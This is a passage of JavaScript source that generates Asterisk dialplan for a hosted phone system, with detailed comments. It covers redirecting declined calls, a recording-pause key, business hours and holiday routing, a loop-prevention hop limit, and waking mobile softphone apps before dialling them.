 * Every leg a decline-aware Dial places gets a hangup handler (declpre, run
 * by Dial's b() on the called channel). When that leg ends with a refusal --
 * 486 Busy Here, cause 17, or 603 Decline, cause 21 -- the handler redirects
 * the caller to DECLINE_GOTO, the label just after that Dial: a line's
 * mailbox (or the hang-up a line without one has), a group's fallback.
 * Leaving the Dial hangs up every phone still ringing. Anything else that
 * ends a leg -- answered elsewhere, no answer, a phone that is offline, an
 * app that never woke -- is not a decline and changes nothing.
 *
 * DECLINE_CALLER and DECLINE_GOTO are set by the Dial's own extension just
 * before it, with two underscores so they reach a leg dialled through a
 * Local channel too (an app beside a desk phone; see renderAppLegs). The
 * SHARED marker on the caller makes the first decline the only one: two
 * phones declining together, and the legs Dial hangs up after the redirect
 * carrying the caller's 17 with them, do not redirect a second time. It is
 * cleared before every such Dial, so a caller moved on to another
 * destination can be declined there too.
 *
 * An answered call is never taken away. An app that said busy just as the desk
 * phone was picked up did that, for two reasons:
 *
 * The phone behind an app's leg (APP_BEHIND) is rung by a second Dial, going
 * on beside the caller's own, which can be answered halfway through whatever
 * this does. So only the legs of the caller's own Dial are watched, where the
 * handler runs inside that Dial. The app's refusal ends its leg with the same
 * cause, and that leg is one of them.
 *
 * And a leg the Dial ends because another was answered can still say 17: the
 * phone's own busy, arriving in that moment, takes the place of "answered
 * elsewhere". So the handler looks whether any leg is up (DECLINE_LEGS), which
 * one is from the moment the Dial has seen it answered.
 */
function renderDeclined(tenant) {
  const pauseKey = pauseKeyOn(settingsFor(tenant.id));
  return [
    `[declpre-${tenant.id}]`,
    '; On a called leg, before it rings: watch for it declining, if the Dial asked.',
    `exten => s,1,Gosub(redirpre-${tenant.id},s,1)`,
    ' same => n,GotoIf($["${DECLINE_CALLER}" = ""]?done)',
    // After that line, so a phone rung to say somebody dialled 911 has no key.
    ...pauseKey,
    ' same => n,GotoIf($["${APP_BEHIND}" != ""]?done)',
    ` same => n,Set(CHANNEL(hangup_handler_push)=declined-${tenant.id},s,1)`,
    ' same => n,Set(SHARED(DECLINE_LEGS,${DECLINE_CALLER})=${CHANNEL}&${SHARED(DECLINE_LEGS,${DECLINE_CALLER})})',
    ' same => n(done),Return()',
    '',
    `[declined-${tenant.id}]`,
    '; A called leg has ended. Declined (486 = cause 17, 603 = cause 21): move the caller on.',
    'exten => s,1,GotoIf($["${HANGUPCAUSE}" != "17" & "${HANGUPCAUSE}" != "21"]?done)',
    ' same => n,GotoIf($["${SHARED(DECLINED,${DECLINE_CALLER})}" != ""]?done)',
    ' same => n,Set(LEGS=${SHARED(DECLINE_LEGS,${DECLINE_CALLER})})',
    ' same => n(leg),GotoIf($["${LEGS}" = ""]?nobody)',
    ' same => n,GotoIf($["${IMPORT(${CUT(LEGS,&,1)},CHANNEL(state))}" = "Up"]?done)',
    ' same => n,Set(LEGS=${CUT(LEGS,&,2-)})',
    ' same => n,Goto(leg)',
    ' same => n(nobody),Set(SHARED(DECLINED,${DECLINE_CALLER})=${CHANNEL})',
    ' same => n,Verbose(2,${CHANNEL} declined the call (cause ${HANGUPCAUSE}) -- ${DECLINE_CALLER} goes to ${DECLINE_GOTO})',
    ' same => n,ChannelRedirect(${DECLINE_CALLER},${DECLINE_GOTO})',
    ' same => n(done),Return()',
    '',
    ...(pauseKey.length
      ? [
          `[recpre-${tenant.id}]`,
          '; On the phone of somebody a queue rings: the pause key, and the watch every leg has.',
          `exten => s,1,Gosub(redirpre-${tenant.id},s,1)`,
          ...pauseKey,
          ' same => n,Return()',
          '',
        ]
      : []),
  ];
}

/** The pause key's name on the switch, the account's own (features.conf). */
const PAUSE_FEATURE = (tenantId) => `recpause${Number(tenantId)}`;

/**
 * Turns the pause key on for the phone this runs on, or nothing at all for an
 * account that has none.
 *
 * Only a phone can have it: RECPAUSE is written on the account's own endpoints
 * and is not inherited, so a caller from outside, a leg to an outside number
 * and a Local channel all find it empty. Whatever was there before is replaced:
 * that was a receptionist's keypad, and this call has left the receptionist.
 *
 * And how long that phone may take between the star and the digit. The switch
 * waits one second, and somebody looking for the 7 takes longer: the key then
 * did nothing and played nothing, not even the error tone. Set on these phones
 * and not in features.conf, because the price of waiting is that a star pressed
 * by itself, for a menu at the other end, is passed on that much later.
 */
const pauseKeyOn = (settings) =>
  pauseCode(settings)
    ? [
        ' same => n,ExecIf($["${RECPAUSE}" != ""]?Set(DYNAMIC_FEATURES=${RECPAUSE}))',
        ` same => n,ExecIf($["\${RECPAUSE}" != ""]?Set(FEATURE(featuredigittimeout)=${PAUSE_KEY_GAP_MS}))`,
      ]
    : [];
const PAUSE_KEY_GAP_MS = 2500;

/** Every account whose phones have the key, and the key. */
const pauseKeys = () =>
  db
    .prepare(
      `SELECT s.*, t.name FROM recording_settings s JOIN tenants t ON t.id = s.tenant_id
        WHERE s.pause_allowed = 1 AND s.pause_code <> '' AND t.status != 'cancelled' ORDER BY t.id`,
    )
    .all()
    .map((s) => ({ tenantId: s.tenant_id, name: s.name, code: pauseCode(s) }))
    .filter((s) => s.code);

/**
 * What the pause key runs, on the phone of whoever pressed it.
 *
 * The portal does the pausing (services/recording-key.js): it is what knows
 * which channel the recording is on and whether it is paused already. The
 * phone waits here for its answer, two seconds and no more, and what is played
 * is what happened: falling for paused, rising for recording again, and the
 * error tone for anything else, the portal not being there included. Nobody
 * reads out a card number on the strength of a key that did nothing.
 *
 * Whoever pressed it is out of the audio for that moment; the other end is not
 * told and hears nothing. RP_N counts the presses on this phone, so the answer
 * to an earlier one can never be taken for the answer to this one.
 */
function renderPauseKey() {
  if (!pauseKeys().length) return [];
  const over = (label, sound) => [
    ` same => n(${label}),NoOp(\${DB_DELETE(recpause/\${RP_ID})})`,
    ` same => n,Playback(${sound})`,
    ' same => n,Return()',
  ];
  return [
    '[recpause]',
    '; The key that pauses a recording, pressed during a call.',
    'exten => s,1,Set(RP_N=$[0${RP_N} + 1])',
    ` same => n,Set(RP_ID=${keep('name', '${UNIQUEID}')}-\${RP_N})`,
    ` same => n,UserEvent(${PAUSE_EVENT},FEndpoint: ${keep('name', '${CHANNEL(endpoint)}')},FChannel: \${CHANNEL},FId: \${RP_ID})`,
    ' same => n,Set(RP_I=0)',
    ' same => n(wait),Wait(0.1)',
    ' same => n,Set(RP_SAID=${DB(recpause/${RP_ID})})',
    ...['paused', 'resumed', 'no'].map((said) => ` same => n,GotoIf($["\${RP_SAID}" = "${said}"]?${said})`),
    ' same => n,Set(RP_I=$[${RP_I} + 1])',
    ' same => n,GotoIf($[${RP_I} < 20]?wait)',
    ...over('no', PAUSE_SOUNDS.no),
    ...over('paused', PAUSE_SOUNDS.paused),
    ...over('resumed', PAUSE_SOUNDS.resumed),
    '',
  ];
}

/** Tones from the core set every installation has. The doctor looks for them. */
export const PAUSE_SOUNDS = { paused: 'descending-2tone', resumed: 'ascending-2tone', no: 'beeperr' };

const notRecorded = (names) => {
  const root = process.env.ASTERISK_SOUNDS_DIR || '/var/lib/asterisk/sounds';
  return names.filter((name) => !soundRecorded(name, [path.join(root, 'en'), root]));
};

/** Which of those this switch does not have, while an account has the key. */
export const missingPauseSounds = () => (pauseKeys().length ? notRecorded(Object.values(PAUSE_SOUNDS)) : []);

/** The same for "press 1 to accept this call", while a line asks it. */
export function missingAskSounds() {
  const lines = db.prepare("SELECT * FROM extensions WHERE forward_confirm = 1 AND status = 'active'").all();
  const asks = lines.some((e) => asksFirst(db.prepare('SELECT * FROM tenants WHERE id = ?').get(e.tenant_id), e));
  return asks ? notRecorded(ASK_PROMPTS) : [];
}

/**
 * The lines before a decline-aware Dial: who is calling, and where a decline
 * sends them -- the `declined` label of this same extension.
 */
const declineAware = (tenant, number) => [
  ...pauseKeyOn(settingsFor(tenant.id)),
  legsFor(),
  ' same => n,Set(SHARED(DECLINED)=)',
  ' same => n,Set(SHARED(DECLINE_LEGS)=)',
  ' same => n,Set(__DECLINE_CALLER=${CHANNEL})',
  ` same => n,Set(__DECLINE_GOTO=tenant-${tenant.id},${number},declined)`,
];

const DAYS = ['sun', 'mon', 'tue', 'wed', 'thu', 'fri', 'sat'];
const TIME_OF_DAY = /^([01]\d|2[0-3]):[0-5]\d$/;
const MONTHS = ['jan', 'feb', 'mar', 'apr', 'may', 'jun', 'jul', 'aug', 'sep', 'oct', 'nov', 'dec'];

/**
 * Whether the office is open, decided per call.
 *
 * Three things in order, and the order is the design:
 *
 *   1. the manual override, read from Asterisk's own database rather than
 *      compiled in. Somebody closing early for a funeral presses a button and
 *      the next call is answered by the night greeting -- compiled into the
 *      dialplan it would wait for a config sync, which on a cron is up to a
 *      minute and after a failed sync is forever. The portal writes the key
 *      over AMI; a switch that has never been written to reads empty, which
 *      falls through to the schedule, so the feature degrades to "follows the
 *      hours" rather than breaking.
 *
 *   2. holidays, before the weekly hours, because a holiday that falls on a
 *      Tuesday has to beat Tuesday.
 *
 *   3. the weekly schedule.
 *
 * GotoIfTime takes the timezone as its fifth field, so the account's own
 * timezone decides and no conversion happens here. Storing UTC would be wrong
 * twice a year, and an account that says "we open at nine" means nine where
 * they are.
 */
function renderHours(tenant) {
  const days = db
    .prepare('SELECT * FROM business_hours WHERE tenant_id = ? ORDER BY weekday')
    .all(tenant.id);
  const holidays = db.prepare('SELECT * FROM holidays WHERE tenant_id = ? ORDER BY on_date').all(tenant.id);

  // Nothing configured: the account has no hours, so it is never closed and
  // the whole branch is a Return. Rendered rather than omitted for the same
  // reason as the hop guard -- every DID gosubs into it.
  const configured = days.some((d) => !d.closed) || holidays.length > 0;
  const L = ['; ---- business hours ----', `[hours-${tenant.id}]`];

  if (!configured) {
    L.push(
      'exten => s,1,Set(__NIGHT=0)',
      ' same => n,Return()',
      '',
    );
    return L;
  }

  const tz = tenant.timezone || 'America/New_York';
  L.push(`exten => s,1,NoOp(business hours for ${sanitize(tenant.name)} -- ${tz})`);
  return hoursBody(L, { overrides: [`nightmode/tenant-${tenant.id}`], days, holidays, tz, tenant });
}

/**
 * A named schedule's hours (services/schedules.js), as [hours-<t>-s<id>].
 * The same rules as the account's, in the same order, with the schedule's
 * own button checked before the account's -- so "Close now" on the account
 * still closes everything, and a schedule can be held open or closed on its
 * own. A schedule with no hours at all is always open, as the account is.
 */
function renderScheduleHours(tenant, schedule) {
  // Times are checked again here, whatever wrote them: they go into the
  // dialplan as they are.
  const ok = (t) => TIME_OF_DAY.test(String(t ?? ''));
  const days = hoursOf(schedule.id).filter((d) => ok(d.open_time) && ok(d.close_time));
  const holidays = holidaysOf(schedule.id).filter((h) => h.closed || (ok(h.open_time) && ok(h.close_time)));
  const tz = zoneOf(tenant, schedule);
  const L = [`; ---- opening hours: ${sanitize(schedule.name)} ----`, `[hours-${tenant.id}-s${schedule.id}]`];
  L.push(`exten => s,1,NoOp(opening hours ${sanitize(schedule.name)} -- ${tz})`);
  const overrides = [`nightmode/schedule-${schedule.id}`, `nightmode/tenant-${tenant.id}`];
  if (!days.some((d) => !d.closed) && !holidays.length) {
    for (const key of overrides) {
      L.push(
        ` same => n,Set(OVERRIDE=\${DB(${key})})`,
        ' same => n,GotoIf($["${OVERRIDE}" = "open"]?open,1)',
        ' same => n,GotoIf($["${OVERRIDE}" = "closed"]?closed,1)',
      );
    }
    L.push(' same => n,Goto(open,1)', '');
    return hoursTail(L, { holidays: [], tenant });
  }
  return hoursBody(L, { overrides, days, holidays, tz, tenant });
}

/** The override lookups, holidays, week and the open/closed/holiday exits of an hours context. */
function hoursBody(L, { overrides, days, holidays, tz, tenant }) {
  // The override. Read live, so it is not in the generated file at all beyond
  // the lookup itself.
  for (const key of overrides) {
    L.push(
      ` same => n,Set(OVERRIDE=\${DB(${key})})`,
      ' same => n,GotoIf($["${OVERRIDE}" = "open"]?open,1)',
      ' same => n,GotoIf($["${OVERRIDE}" = "closed"]?closed,1)',
    );
  }

  for (const h of holidays) {
    const when = holidayWhen(h);
    if (!when) continue;
    // A half day is a holiday too: open between these hours, closed outside
    // them. Two lines, and the open one has to come first or the closed one
    // swallows it.
    if (!h.closed && h.open_time && h.close_time) {
      L.push(
        `; ${sanitize(h.name)} -- open ${h.open_time}-${h.close_time}`,
        ` same => n,GotoIfTime(${h.open_time}-${h.close_time},*,${when.mday},${when.month},${tz}?open,1)`,
      );
    }
    L.push(
      `; ${sanitize(h.name)}`,
      ` same => n,GotoIfTime(*,*,${when.mday},${when.month},${tz}?holiday-${h.id},1)`,
    );
  }

  for (const d of days) {
    if (d.closed) continue;
    L.push(
      ` same => n,GotoIfTime(${d.open_time}-${d.close_time},${DAYS[d.weekday]},*,*,${tz}?open,1)`,
    );
  }

  // Anything the schedule did not claim is out of hours. A day with no row at
  // all lands here, which is why a half-filled table means closed at weekends
  // rather than open around the clock.
  L.push(' same => n,Goto(closed,1)', '');
  return hoursTail(L, { holidays, tenant });
}

function hoursTail(L, { holidays, tenant }) {
  L.push(
    'exten => open,1,Set(__NIGHT=0)',
    ' same => n,Set(__NIGHT_DEST=)',
    ' same => n,Return()',
    '',
    'exten => closed,1,Set(__NIGHT=1)',
    // Empty means "use the account's after-hours destination", resolved in
    // the afterhours context rather than here.
    ' same => n,Set(__NIGHT_DEST=)',
    ' same => n,Return()',
    '',
  );

  // A holiday with a destination of its own. "Closed for Christmas, back on
  // the 2nd" and "closed for the evening" want different greetings, and a
  // business that cannot say the first ends up saying neither.
  for (const h of holidays) {
    const target = h.dest_type ? destinationNumber(tenant.id, h.dest_type, h.dest_id) : null;
    L.push(
      `exten => holiday-${h.id},1,NoOp(${sanitize(h.name)})`,
      ' same => n,Set(__NIGHT=1)',
      ` same => n,Set(__NIGHT_DEST=${target ?? ''})`,
      ' same => n,Return()',
      '',
    );
  }

  return L;
}

/** The mday/month pair GotoIfTime wants, from a stored holiday date. */
function holidayWhen(h) {
  const parts = String(h.on_date || '').split('-');
  // MM-DD for one that recurs every year, YYYY-MM-DD for a one-off. Both end
  // with month and day, so take from the end.
  if (parts.length < 2) return null;
  const day = Number(parts[parts.length - 1]);
  const month = Number(parts[parts.length - 2]);
  if (!Number.isInteger(day) || !Number.isInteger(month) || month < 1 || month > 12) return null;
  return { mday: String(day), month: MONTHS[month - 1] };
}

/**
 * Where a call goes while the office is closed.
 *
 * Empty is deliberately a no-op rather than a hang-up: an account that
 * switches hours on without choosing a destination should see no change, not
 * discover at 6pm that its calls have started disappearing.
 */
function renderAfterHours(tenant) {
  if (!nightRoutingActive(tenant)) return [];
  return closedContext(tenant, {
    header: '; ---- after hours ----',
    context: `afterhours-${tenant.id}`,
    type: tenant.after_hours_type,
    id: tenant.after_hours_id,
    prompt: tenant.after_hours_prompt,
  });
}

/**
 * Where a named schedule sends callers while closed, as
 * [afterhours-<t>-s<id>]: its own destination, or the account's after-hours
 * setting (and announcement) when it has none of its own.
 */
function renderScheduleAfterHours(tenant, schedule) {
  const own = Boolean(schedule.closed_type);
  return closedContext(tenant, {
    header: `; ---- closed: ${sanitize(schedule.name)} ----`,
    context: `afterhours-${tenant.id}-s${schedule.id}`,
    type: own ? schedule.closed_type : tenant.after_hours_type,
    id: own ? schedule.closed_id : tenant.after_hours_id,
    prompt: own ? '' : tenant.after_hours_prompt,
  });
}

function closedContext(tenant, { header, context, type, id, prompt }) {
  const target =
    type && !['hangup', 'voicemail'].includes(type)
      ? destinationNumber(tenant.id, type, id)
      : null;

  const L = [header, `[${context}]`];
  L.push(
    `exten => s,1,NoOp(closed -- \${NIGHT_DEST})`,
    // The account's after-hours announcement, when it has uploaded one: said
    // once, before the call goes wherever it goes. Nothing at all otherwise.
    ...(promptPathFor(tenant.id, prompt) && String(prompt).startsWith('prompt:')
      ? [' same => n,Answer()', ` same => n,Playback(${promptPathFor(tenant.id, prompt)})`]
      : []),
    // A holiday's own destination beats the account default.
    ` same => n,GotoIf($["\${NIGHT_DEST}" != ""]?tenant-${tenant.id},\${NIGHT_DEST},1)`,
  );

  if (type === 'voicemail' && id) {
    L.push(' same => n,Answer()', didVoicemail(tenant, id, 'after hours'), ' same => n,Hangup()');
  } else if (target) {
    L.push(` same => n,Goto(tenant-${tenant.id},${target},1)`);
  } else if (type === 'hangup') {
    L.push(' same => n,Answer()', ' same => n,Playback(vm-goodbye)', ' same => n,Hangup()');
  } else {
    // Reachable only via a holiday's own destination, and that Goto already
    // left this context. Anything arriving here has nowhere to be sent, so it
    // is answered rather than dropped without a word.
    L.push(' same => n,Answer()', ' same => n,Playback(vm-goodbye)', ' same => n,Hangup()');
  }
  L.push('');
  return L;
}

/**
 * The opening-hours check at the top of an inbound number: the account's
 * hours, or the most specific named schedule that applies to the number
 * (services/schedules.js, scheduleFor). An account with no schedules takes
 * the first branch for every number, which is exactly what it rendered
 * before schedules existed.
 */
function hoursCheck(tenant, did) {
  const { schedule } = scheduleFor(tenant, 'did', did.id);
  // A schedule that sends nobody anywhere while closed changes nothing: the
  // number goes on following the account's hours, holidays and all.
  if (schedule && scheduleRoutingActive(tenant, schedule)) {
    return [
      ` same => n,Gosub(hours-${tenant.id}-s${schedule.id},s,1)`,
      ` same => n,GotoIf($["\${NIGHT}" = "1"]?afterhours-${tenant.id}-s${schedule.id},s,1)`,
    ];
  }
  return nightRoutingActive(tenant)
    ? [
        ` same => n,Gosub(hours-${tenant.id},s,1)`,
        ` same => n,GotoIf($["\${NIGHT}" = "1"]?afterhours-${tenant.id},s,1)`,
      ]
    : [];
}

/**
 * The same question for a named schedule: its own closed destination, the
 * account's, or one of its holidays with a destination. A schedule that
 * sends nobody anywhere while closed changes nothing, as the account's
 * hours without a destination change nothing.
 */
function scheduleRoutingActive(tenant, schedule) {
  if (schedule.closed_type || tenant.after_hours_type) return true;
  return holidaysOf(schedule.id).some((h) => h.dest_type);
}

/**
 * Whether closed hours actually route anywhere.
 *
 * An account can have a schedule and no destination, and that combination is
 * deliberately a no-op: switching hours on without choosing where calls go
 * should change nothing, not make calls start disappearing at 6pm. So the
 * branch is only emitted when there is somewhere for it to go -- either the
 * account's own after-hours destination, or a holiday carrying one.
 */
function nightRoutingActive(tenant) {
  if (tenant.after_hours_type) return true;
  const withDest = db
    .prepare("SELECT count(*) AS n FROM holidays WHERE tenant_id = ? AND dest_type != ''")
    .get(tenant.id).n;
  return withDest > 0;
}

/**
 * A cap on how many times one call may be handed on.
 *
 * Routing is a graph the customer draws, and nothing stops them drawing a
 * cycle. A menu whose "press 2" is a ring group whose no-answer fallback is
 * that menu: each hop is individually correct, so nothing refuses the save,
 * and Asterisk has no hop count of its own. The caller hears greeting,
 * ringing, greeting, ringing until they give up. The channel is held the whole
 * time and on a metered trunk it is money, and no screen in the portal would
 * ever mention it.
 *
 * A subroutine rather than a check at each site, because the count has to be
 * one number for the whole call. `__HOPS` is inherited across Goto, the
 * bridge and the transfer, which is exactly the scope a hop count needs --
 * a plain HOPS would reset the moment the call entered another context, which
 * is the same moment the loop closes.
 *
 * Every place a call is *handed on* gosubs here. Deliberately not the places a
 * call is answered: a caller pressing 1 five times in one menu is not a loop,
 * they are being indecisive, and cutting them off for it would be a bug that
 * looks exactly like this feature working.
 */
function renderHopGuard(tenant) {
  const cap = Number(tenant.max_hops ?? 0);
  const L = ['; ---- loop protection ----'];

  if (cap <= 0) {
    // Off for this account. The subroutine still exists, because every hop in
    // the generated dialplan calls it -- a missing context would fail each of
    // those with a warning and drop the call, which is a far worse outcome
    // than the loop it was meant to prevent.
    L.push(
      `[hops-${tenant.id}]`,
      'exten => s,1,Return()',
      '',
    );
    return L;
  }

  const target =
    tenant.hop_limit_type && tenant.hop_limit_type !== 'hangup'
      ? destinationNumber(tenant.id, tenant.hop_limit_type, tenant.hop_limit_id)
      : null;

  L.push(
    `[hops-${tenant.id}]`,
    'exten => s,1,Set(__HOPS=${IF($["${HOPS}" = ""]?1:$[${HOPS} + 1])})',
    `exten => s,n,GotoIf($[\${HOPS} > ${cap}]?limit,1)`,
    ' same => n,Return()',
    '',
    `exten => limit,1,NoOp(LOOP: call passed ${cap} hops on ${sanitize(tenant.name)} -- routing has a cycle)`,
    // Logged at warning level, because this is the only trace anybody gets.
    // A call cut off here is a routing bug and somebody has to be able to
    // find out it happened.
    ` same => n,Log(WARNING, hop limit ${cap} reached: \${CALLERID(num)} via \${CHANNEL(endpoint)})`,
  );

  if (target) {
    L.push(` same => n,Goto(tenant-${tenant.id},${target},1)`, '');
  } else {
    // The honest default. A loop means the routing is wrong; dropping the
    // caller into a mailbox nobody checks hides that from everybody.
    L.push(
      ' same => n,Answer()',
      ' same => n,Playback(ss-noservice)',
      ' same => n,Hangup()',
      '',
    );
  }
  return L;
}

/** One hop, counted. Emitted at every place a call is handed on. */
const countHop = (tenant) => ` same => n,Gosub(hops-${tenant.id},s,1)`;

/**
 * How long to wait for a woken app to register, in seconds. 0 turns the whole
 * mechanism off, for a deployment that would rather have the missed calls than
 * the delay.
 *
 * Eight, not three. Three was sized for a handset that was usually registered
 * already, when the app held a foreground service open and the wake was the
 * rare recovery path. The app no longer runs in the background at all, so
 * every call to it now pays a cold start: FCM delivery, then a JavaScript
 * bundle loading headless, then TLS, then REGISTER. Three seconds covers the
 * fast half of that and cuts off the rest.
 *
 * Raising the ceiling is close to free in the common case, because the wait
 * ends the moment the endpoint stops being UNAVAILABLE rather than running to
 * the limit -- a phone that wakes in one second delays the caller by one
 * second. It costs only where the handset is genuinely unreachable, which is
 * the case that was going to end in voicemail regardless.
 */
const wakeSeconds = () => Math.max(0, Number(process.env.MOBILE_WAKE_SECONDS ?? 8));

/** How often the wait re-checks. Short, so a fast app is not made to wait. */
const WAKE_TICK = 0.25;

/**
 * Whether this deployment wakes apps at all.
 *
 * One answer, read by both halves, because they must not disagree. The context
 * is generated from it and the Gosub into that context is emitted from it -- so
 * a deployment with push switched off produced a line that jumped into a
 * context that was never written, and a Gosub to a context that does not exist
 * fails the call. Turning push *off* would have made every line with an app on
 * it uncallable.
 */
const wakingApps = () => wakeSeconds() > 0 && pushStatus().configured;

/**
 * Every line on the account with a mobile app that *rings* on it, keyed by
 * extension number.
 *
 * One query, read by everything that has to answer "is there an app behind
 * this number": the line's own dialplan, the ring groups it belongs to, the
 * queues it takes calls for, and the wake context all three call into. Asked
 * separately in each place, the four answers drift, and the way they drift is
 * a Gosub into an extension nobody generated.
 *
 * Rings, not merely sits: an app that its line does not dial -- one whose
 * own Do Not Disturb is on, see ringable -- is left out. Waking it would hold
 * every caller for the full window on a handset that was never going to
 * ring, and light up a phone somebody asked to stay quiet.
 */
function appLines(tenantId) {
  const rows = db
    .prepare(
      // The holder filter is the same one lineDevices and the extension's own
      // block apply, and it has to be: an app belonging to a disabled login
      // is not dialled by any of them, so waiting for it would hold every
      // caller for the full window on a handset nothing was ever going to
      // ring.
      `SELECT e.id, e.number, d.id AS device_id, ${ringColumns()}
         FROM extensions e
         JOIN devices d ON (d.extension_id = e.id OR d.hotdesk_extension_id = e.id) AND d.status = 'active'
         LEFT JOIN users u ON u.id = d.user_id
        WHERE e.tenant_id = ? AND e.status = 'active'
          AND (d.user_id IS NULL OR u.status = 'active')
        ORDER BY e.number, d.id`,
    )
    .all(tenantId);
  // Every device first, because which apps ring is a question about the
  // whole line: an app on its own rings, and the same app beside a desk
  // phone does not.
  const perLine = new Map();
  for (const r of rows) {
    const number = String(r.number);
    const line = perLine.get(number) ?? { id: r.id, number, devices: [] };
    line.devices.push(r);
    perLine.set(number, line);
  }
  const byNumber = new Map();
  for (const line of perLine.values()) {
    const rings = ringable(line.devices);
    const apps = rings.filter((d) => d.kind === 'mobile');
    if (!apps.length) continue;
    byNumber.set(line.number, {
      id: line.id,
      number: line.number,
      endpoints: apps.map((d) => d.sip_username),
      apps: apps.map((d) => ({ id: d.device_id, sip: d.sip_username })),
      // A desk phone (or any handset) rings beside the app on this line. The
      // line's own call then does not wait for the app -- see renderAppLegs.
      // A test phone is not one: how an app is woken must not change because
      // somebody is trying a template out.
      hasHandset: rings.some((d) => d.kind !== 'mobile' && !isTestPhone(d)),
    });
  }
  return byNumber;
}

/**
 * How many app installs on the account the dialplan is expected to wake.
 *
 * Read by the sync's "no wake step" warning, so that it counts what the
 * dialplan counts. An app its line does not ring is not one a missing wake
 * step fails, and warning about it would send somebody looking for a push
 * problem on an account that has none.
 */
export function wakeableInstalls(tenantId) {
  let n = 0;
  for (const line of appLines(tenantId).values()) n += line.endpoints.length;
  return n;
}

/** Those of a member list that have an app on them, in the order given. */
const appsAmong = (lines, numbers) => numbers.map((n) => lines.get(String(n))).filter(Boolean);

/**
 * One entry in the wake context: raise the event for every line behind this
 * number, then hold the caller until the apps are back.
 *
 * `waiting` is what separates a queue from everything else. A ring group and
 * an extension dial once, so an app that registers after the Dial has gone
 * out does not ring at all -- the caller has to be held. A queue keeps
 * looking at its members for as long as somebody is waiting in it, so the
 * event alone is enough there and holding the caller before they enter the
 * queue would only delay their place in it.
 *
 * Waiting means waiting for *all* of them, and that is a deliberate
 * difference from the single line below it. The handsets on one line are one
 * person, so the first one back is that person answered for; the lines in a
 * group are different people, and dialling the moment the quickest phone
 * registers drops the rest from a call that was addressed to all of them. The
 * cost is that one member with a phone that is switched off holds every
 * caller for the full window -- MOBILE_WAKE_SECONDS, over ringback rather
 * than silence, and shorten it if that is the trade an account would rather
 * not make.
 */
function wakeEntry(tenant, number, lines, what, { waiting }) {
  const installs = lines.reduce((n, l) => n + l.endpoints.length, 0);
  const L = [`exten => ${number},1,NoOp(waking ${installs} app install(s) ${what})`];
  for (const line of lines) {
    // Everything the portal needs to know which line to wake and what to put
    // on the handset's screen before the INVITE arrives. The extension *id*
    // rather than the number: the number is unique per account and the id is
    // unique full stop, so the handler needs no second lookup to know whose
    // line this is.
    L.push(
      ` same => n,UserEvent(PushWake,PTenant: ${tenant.id},PExtId: ${line.id},` +
        `PExten: ${line.number},PCaller: \${CALLERID(num)},PName: \${CALLERID(name)})`,
    );
  }
  if (!waiting) {
    L.push(' same => n,Return()', '');
    return L;
  }

  const ticks = Math.max(1, Math.round(wakeSeconds() / WAKE_TICK));
  L.push(
    // Ringback, so the wait is not silence.
    //
    // Nothing has answered and nothing is ringing yet, so without this the
    // caller gets dead air for however long the wake takes -- which was
    // tolerable at three seconds and is not at eight. Ringing() sends 180
    // and the caller hears their own network's ringback, which is also the
    // truth: the phone is about to ring.
    //
    // Safe when the wait turns out to be zero. A handset that is already
    // registered leaves the loop on the first check, and all this costs is a
    // 180 sent a fraction of a second before Dial() would have sent one.
    //
    // Both forms, because by here the caller's channel may already have been
    // answered -- by an IVR they pressed a key on, by a ring group's
    // announcement, by a recording notice -- and a 180 on an answered channel
    // is dropped on the floor. That is the case that would have been silent,
    // so it is the one that needs the tone generated into the audio instead.
    ' same => n,ExecIf($["${CHANNEL(state)}" != "Up"]?Ringing())',
    ' same => n,ExecIf($["${CHANNEL(state)}" = "Up"]?Playtones(ring))',
    ' same => n,Set(PWTRY=0)',
    // The label has to sit on an application. A bare `same => n(poll)` is
    // not a priority Asterisk will load -- it rejects the extension, and a
    // rejected extension is a line nobody can call.
    ' same => n(poll),NoOp(waiting for the app to register: try ${PWTRY})',
  );
  lines.forEach((line, i) => {
    // Any one handset on this line registering is enough for this line: the
    // Dial that follows rings all of them, and holding the caller while a
    // second phone in the same pocket wakes would let the slowest device
    // somebody owns set the delay on every call.
    for (const ep of line.endpoints) {
      L.push(` same => n,GotoIf($["\${DEVICE_STATE(PJSIP/${ep})}"!="UNAVAILABLE"]?up${i})`);
    }
    L.push(
      ' same => n,Goto(again)',
      ` same => n(up${i}),NoOp(${line.number} is registered)`,
    );
  });
  L.push(
    // Falling off the end of the list means every line checked out.
    ' same => n,Goto(ready)',
    ' same => n(again),Set(PWTRY=$[${PWTRY} + 1])',
    ` same => n,GotoIf($[\${PWTRY} >= ${ticks}]?gaveup)`,
    ` same => n,Wait(${WAKE_TICK})`,
    ' same => n,Goto(poll)',
    /*
     * The wait ran out. Say so, per line whose app never came.
     *
     * This is the one fact about a missed call that needs nothing from the
     * phone: the push went out, the switch waited its whole window, and no
     * contact appeared. A phone that Android or its maker has put to sleep
     * produces no trace of its own -- the app never ran -- so without this
     * the record of a missed call was a caller's word. The portal stamps it
     * on the install; the app's Settings screen and the doctor read it.
     */
    ' same => n(gaveup),NoOp(the wait for the app ran out)',
  );
  lines.forEach((line, i) => {
    for (const ep of line.endpoints) {
      L.push(` same => n,GotoIf($["\${DEVICE_STATE(PJSIP/${ep})}"!="UNAVAILABLE"]?woke${i})`);
    }
    L.push(
      ` same => n,UserEvent(PushWakeMissed,PTenant: ${tenant.id},PExtId: ${line.id},PExten: ${line.number})`,
      ` same => n(woke${i}),NoOp(${line.number}: checked)`,
    );
  });
  L.push(
    // Whatever the tone was, it stops here: the Dial that follows does its own
    // ringback, and a tone left running would play under it.
    ' same => n(ready),StopPlaytones()',
    ' same => n,Return()',
    '',
  );
  return L;
}

/**
 * Waking a mobile app before the call is dialled at it.
 *
 * The thing that makes a mobile softphone different from a desk phone is that
 * the operating system suspends it, which closes the socket its registration
 * lived on. `Dial(PJSIP/their-app)` against an endpoint with no contact fails
 * at once -- so without this the caller hears the phone ring out while the
 * handset in somebody's pocket never lights up, and nothing in that sequence
 * is an error anywhere.
 *
 * So: raise a UserEvent, which the portal is listening for on AMI, and it asks
 * Apple or Google to wake the app. Then wait -- but only until the endpoint
 * actually appears, which for a warm app is well under a second. The full
 * timeout is only spent when nothing is coming, and that is the case where the
 * call was going to fail regardless.
 *
 * A UserEvent rather than CURL() or System(): the portal already holds an AMI
 * connection and already reads UserEvents (see CallQuality), so this needs no
 * new credential on the switch, no HTTP client in the dialplan, and no shell
 * command running as the Asterisk user for every inbound call.
 *
 * Rendered only when push is actually configured. Without it there is nothing
 * to wake the app *with*, and every call to a line with an app on it would
 * spend the timeout achieving nothing.
 *
 * One entry per number that can ring an app: the line itself, and every ring
